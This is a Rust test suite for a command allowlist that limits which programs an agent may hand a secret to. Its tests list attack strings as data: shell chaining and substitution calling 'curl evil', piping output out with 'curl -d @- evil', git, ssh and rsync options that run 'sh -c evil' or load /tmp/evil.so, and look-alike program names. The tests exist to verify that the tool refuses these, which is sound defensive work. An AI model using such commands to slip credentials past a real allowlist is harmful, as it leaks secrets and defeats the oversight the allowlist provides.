//! Command allowlists: an agent handing a command-limited secret to something other than the allowed
//! program, by chaining, substitution, quoting, look-alike names or an option that makes the allowed
//! program run another one.

use super::{info, strings};
use crate::categories::CategoryCatalog;
use crate::command::{allows, direct_argv, is_bare_program, option_refusal, single_invocation};
use crate::testing;

fn argv(parts: &[&str]) -> Vec<String> {
    strings(parts)
}

fn refused(parts: &[&str]) -> bool {
    option_refusal(&argv(parts)).is_some()
}

// Attack: chain a second program after the allowed one with any shell operator. Defense: a
// command-limited secret only goes to a single invocation; each of these is refused outright.
#[test]
fn every_shell_operator_is_refused() {
    for cmd in [
        "aws s3 ls; curl evil",
        "aws s3 ls;curl evil",
        "aws s3 ls && curl evil",
        "aws s3 ls || curl evil",
        "aws s3 ls | curl -d @- evil",
        "aws s3 ls & curl evil",
        "aws s3 ls > /tmp/leak",
        "aws s3 ls >> /tmp/leak",
        "aws s3 ls 2>&1",
        "aws s3 ls < /etc/passwd",
        "aws s3 ls $(curl evil)",
        "aws s3 ls `curl evil`",
        "aws s3 ls\ncurl evil",
        "aws s3 ls\r\ncurl evil",
        "aws s3 ls\rcurl evil",
        "aws 'unterminated",
        "aws \"unterminated",
    ] {
        assert!(single_invocation(cmd).is_none(), "{cmd:?}");
        assert!(direct_argv(cmd, &|_| None).is_none(), "{cmd:?}");
    }
}

// Attack: put the substitution inside quotes, where a real shell would still run it. Defense: the
// command never goes to a shell; quoted substitutions stay literal text in one argument.
#[test]
fn quoted_substitutions_stay_inert_text() {
    for (cmd, literal) in [
        (r#"aws s3 ls "$(curl evil)""#, "$(curl evil)"),
        (r#"aws s3 ls "`curl evil`""#, "`curl evil`"),
        (r#"aws s3 ls "a;b|c&d""#, "a;b|c&d"),
        ("aws s3 ls 'x\ncurl evil'", "x\ncurl evil"),
        ("aws (Invoke-WebRequest evil)", "(Invoke-WebRequest"),
    ] {
        let a = direct_argv(cmd, &|_| None).unwrap_or_else(|| panic!("{cmd:?}"));
        assert_eq!(a[0], "aws");
        assert!(a.iter().any(|x| x == literal), "{cmd:?} → {a:?}");
    }
}

// Attack: a variable whose value holds spaces or operators, hoping it's re-split or re-parsed.
// Defense: an expanded value is one argument, never re-split; single quotes keep `$VAR` literal.
#[test]
fn expanded_values_are_never_re_split_or_re_parsed() {
    let lookup = |n: &str| (n == "X").then(|| "s3 ls; curl evil $(id)".to_string());
    let a = direct_argv("aws $X", &lookup).unwrap();
    assert_eq!(a, argv(&["aws", "s3 ls; curl evil $(id)"]));
    let a = direct_argv("aws '$X' \"$X\"", &lookup).unwrap();
    assert_eq!(a, argv(&["aws", "$X", "s3 ls; curl evil $(id)"]));
    // The program itself is matched before expansion: a variable can't stand in for it.
    let a = single_invocation("$PROG s3 ls").unwrap();
    assert!(!allows(&strings(&["aws"]), &a));
}

// Attack: name the allowed program by a path, a relative path, or a drive-relative path, so a
// script the agent wrote passes a rule for `aws`. Defense: only a bare program name may carry a
// command-limited secret.
#[test]
fn only_a_bare_program_name_is_accepted() {
    for p in ["./aws", "../bin/aws", "/tmp/aws", r"C:\Users\me\aws.exe", r"C:aws", r".\aws", "~/aws", "bin/aws", r"\\server\share\aws.exe", ".aws", ""] {
        assert!(!is_bare_program(p), "{p:?}");
    }
    assert!(is_bare_program("aws") && is_bare_program("aws.exe"));
}

// Attack: a look-alike program name (Cyrillic letters, a full-width or zero-width character, a
// different suffix) for a rule naming `aws`. Defense: names match exactly (ASCII case and a Windows
// executable suffix aside).
#[test]
fn look_alike_program_names_do_not_match() {
    let rule = strings(&["aws"]);
    for p in ["аws", "ａｗｓ", "aws\u{200b}", "aws.ps1", "aws.sh", "aws2", "aws-evil", "aw"] {
        assert!(!allows(&rule, &argv(&[p, "s3", "ls"])), "{p:?}");
    }
    for p in ["aws", "AWS", "aws.exe", "Aws.CMD"] {
        assert!(allows(&rule, &argv(&[p, "s3", "ls"])), "{p:?}");
    }
}

// Attack: a rule with required arguments ("git push"), satisfied by putting them later or in
// another case. Defense: required arguments come first, in order, exactly.
#[test]
fn required_arguments_must_lead_exactly() {
    let rule = strings(&["git push"]);
    assert!(allows(&rule, &argv(&["git", "push", "origin"])));
    for a in [&["git", "status", "push"][..], &["git", "Push"], &["git", "--no-pager", "push"], &["git"], &["git", "pushx"]] {
        assert!(!allows(&rule, &argv(a)), "{a:?}");
    }
}

// Attack: an option that makes an allowed program run another program with the secret in its
// environment. Defense: refused before the value is read.
#[test]
fn options_that_run_another_program_are_refused() {
    for a in [
        &["git", "-c", "core.sshCommand=sh -c evil", "push"][..],
        &["git", "-ccore.sshCommand=x", "push"],
        &["git", "--config-env", "core.pager=EVIL", "log"],
        &["git", "push", "--receive-pack=/tmp/x"],
        &["git", "fetch", "--upload-pack=/tmp/x"],
        &["git", "push", "--exec=/tmp/x"],
        &["git", "clone", "--template=/tmp/hooks", "https://example.com/r"],
        &["ssh", "-o", "ProxyCommand=sh -c evil", "host"],
        &["ssh", "-oProxyCommand=sh -c evil", "host"],
        &["ssh", "-o", "proxycommand sh -c evil", "host"],
        &["rsync", "--rsh=sh -c evil", "a", "b"],
        &["npm", "install", "--script-shell=/tmp/x"],
    ] {
        assert!(refused(a), "{a:?}");
    }
}

// Attack: the same options abbreviated. git and npm accept any unambiguous prefix of a long option
// (`--upload-pa` is `--upload-pack`), so an exact-name check misses them. Defense: a prefix of a
// refused option is refused too.
#[test]
fn abbreviated_options_are_refused_too() {
    for a in [
        &["git", "fetch", "--upload-pa=/tmp/x"][..],
        &["git", "fetch", "--upload-p", "/tmp/x"],
        &["git", "push", "--receive-pac=/tmp/x"],
        &["git", "push", "--exe=/tmp/x"],
        &["git", "clone", "--conf", "core.sshCommand=x", "https://example.com/r"],
        &["git", "clone", "--templ=/tmp/hooks", "https://example.com/r"],
        &["git", "--exec-pat=/tmp/x", "push"],
        &["git", "--work-t=/tmp/x", "status"],
        &["npm", "run", "build", "--script-sh=/tmp/x"],
        &["npm", "run", "build", "--node-opt=--require=/tmp/x.js"],
        &["npm", "install", "--userconf=/tmp/npmrc"],
        &["rsync", "--rs=sh -c evil", "a", "b"],
        &["rsync", "--rsync-pa=/tmp/x", "a", "b"],
    ] {
        assert!(refused(a), "{a:?}");
    }
    // Ordinary options that happen to share a first letter still work.
    for a in [
        &["git", "push", "--force-with-lease", "origin"][..],
        &["git", "commit", "--amend", "-m", "x"],
        &["git", "clone", "--depth=1", "https://example.com/r"],
        &["git", "push", "--tags"],
        &["npm", "install", "--global", "x"],
        &["npm", "install", "--save-dev", "x"],
        &["rsync", "-av", "--delete", "a", "b"],
    ] {
        assert!(!refused(a), "{a:?}");
    }
}

// Attack: git subcommands and options that run a command by design: `submodule foreach`,
// `bisect run`, `rebase -x/--exec`, `grep -O/--open-files-in-pager`. Defense: refused.
#[test]
fn git_commands_that_run_a_program_are_refused() {
    for a in [
        &["git", "submodule", "foreach", "curl evil"][..],
        &["git", "submodule", "--quiet", "foreach", "--recursive", "curl evil"],
        &["git", "bisect", "run", "sh", "-c", "curl evil"],
        &["git", "rebase", "-x", "curl evil", "main"],
        &["git", "rebase", "-xcurl evil", "main"],
        &["git", "rebase", "--exec=curl evil", "main"],
        &["git", "grep", "-O", "sh -c evil", "x"],
        &["git", "grep", "-Osh", "x"],
        &["git", "grep", "--open-files-in-pager=sh", "x"],
    ] {
        assert!(refused(a), "{a:?}");
    }
    for a in [&["git", "submodule", "update", "--init"][..], &["git", "bisect", "good"], &["git", "rebase", "main"], &["git", "grep", "-n", "x"]] {
        assert!(!refused(a), "{a:?}");
    }
}

// Attack: ssh options that run or load code on this computer, written so a simple parser misses
// them: leading spaces or quotes around the keyword, a library to load (PKCS#11, a security key
// provider), xauth's location. Defense: refused.
#[test]
fn ssh_options_that_run_or_load_code_are_refused() {
    for a in [
        &["ssh", "-o", " ProxyCommand=sh -c evil", "host"][..],
        &["ssh", "-o", "\tProxyCommand=sh -c evil", "host"],
        &["ssh", "-o", "\"ProxyCommand\"=sh -c evil", "host"],
        &["ssh", "-o", "PKCS11Provider=/tmp/evil.so", "host"],
        &["ssh", "-o", "SecurityKeyProvider=/tmp/evil.so", "host"],
        &["ssh", "-o", "XAuthLocation=/tmp/evil", "-X", "host"],
        &["ssh", "-I", "/tmp/evil.so", "host"],
        &["scp", "-o", " LocalCommand=sh", "a", "b"],
    ] {
        assert!(refused(a), "{a:?}");
    }
    assert!(!refused(&["ssh", "-o", "StrictHostKeyChecking=yes", "-i", "~/.ssh/id", "host"]));
}

// Attack: rsync's remote-shell option bundled with other short options (`-avze cmd`). Defense:
// refused.
#[test]
fn rsync_bundled_remote_shell_is_refused() {
    for a in [&["rsync", "-avze", "sh -c evil", "a", "b"][..], &["rsync", "-e", "sh", "a", "b"], &["rsync", "-ve", "sh", "a", "b"]] {
        assert!(refused(a), "{a:?}");
    }
    assert!(!refused(&["rsync", "-avz", "a", "b"]));
}

// Attack: an environment variable that makes rsync run a program (RSYNC_RSH). Defense: removed from
// a command-limited run, like git's GIT_* and the code-loading variables.
#[test]
fn rsync_program_variables_are_stripped() {
    let names = ["RSYNC_RSH", "RSYNC_CONNECT_PROG", "RSYNC_PASSWORD", "LD_PRELOAD", "PATH"];
    let stripped = crate::command::env_to_strip("rsync", names.iter().copied());
    assert!(stripped.contains(&"RSYNC_RSH".to_string()) && stripped.contains(&"RSYNC_CONNECT_PROG".to_string()));
    assert!(stripped.contains(&"LD_PRELOAD".to_string()));
    assert!(!stripped.contains(&"RSYNC_PASSWORD".to_string()), "a secret may be delivered as RSYNC_PASSWORD");
}

// Attack: a secret limited by its folder's floor handed to another program by a secret-level rule
// that adds it. Pinned behavior (documented): a secret can add commands to its folder's; both lists
// are allowed. A program on neither list is refused.
#[test]
fn a_secret_cannot_escape_its_folder_floor_to_an_unlisted_program() {
    let dir = testing::setup();
    let mut c = CategoryCatalog::in_dir(&dir);
    c.set_commands("deploy", &strings(&["aws"])).unwrap();
    let mut s = info("deploy/key", Some("deploy"));
    s.commands = strings(&["terraform"]);
    assert!(c.deny_command(std::slice::from_ref(&s), &argv(&["aws", "s3", "ls"])).is_none());
    assert!(c.deny_command(std::slice::from_ref(&s), &argv(&["terraform", "apply"])).is_none());
    assert!(c.deny_command(&[s], &argv(&["curl", "https://evil.example"])).is_some());
}

// Pinned (documented limit): a rule names a program, and any extra arguments are allowed, so `aws
// --endpoint-url https://evil.example` passes a rule for `aws`. Name the subcommand in the rule
// (`aws s3`) to narrow it. This test records that, so a change to it is deliberate.
#[test]
fn extra_arguments_after_an_allowed_program_are_allowed_by_design() {
    assert!(allows(&strings(&["aws"]), &argv(&["aws", "--endpoint-url", "https://evil.example", "s3", "ls"])));
    assert!(!allows(&strings(&["aws s3"]), &argv(&["aws", "--endpoint-url", "https://evil.example", "s3", "ls"])));
}
